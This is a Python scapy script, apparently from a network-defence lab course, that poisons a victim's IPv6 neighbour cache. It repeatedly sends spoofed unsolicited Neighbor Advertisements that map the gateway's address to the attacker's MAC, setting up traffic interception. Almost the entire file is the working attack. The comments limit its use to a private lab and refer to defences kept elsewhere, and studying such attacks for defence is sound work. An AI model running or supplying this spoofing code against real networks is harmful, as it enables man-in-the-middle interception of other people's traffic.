#!/usr/bin/env python3
"""
IPv6 neighbour-cache poisoning via an unsolicited Neighbor Advertisement.

Same goal as ndp_ns_spoof.py, the other way round: instead of abusing a
request, the attacker proactively "announces" that the gateway's address now
lives at the attacker's MAC. Lab exercise for Practical Network Defense; run
only inside your own virtual lab. Defences are in scripts/README.md.

Addresses use the RFC 3849 documentation prefix; set them to your lab values.
"""
from scapy.all import IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, send

GATEWAY      = "2001:db8:1382::1"        # address we claim (the victim's router)
VICTIM       = "2001:db8:1382::a"        # host whose cache we poison
ATTACKER_MAC = "aa:bb:cc:dd:ee:ff"       # our MAC

pkt = (
    IPv6(src=GATEWAY, dst=VICTIM)
    / ICMPv6ND_NA(R=0, tgt=GATEWAY)                 # R=0: we are not a router
    / ICMPv6NDOptDstLLAddr(lladdr=ATTACKER_MAC)      # map the gateway to our MAC
)

send(pkt, loop=1, inter=1)
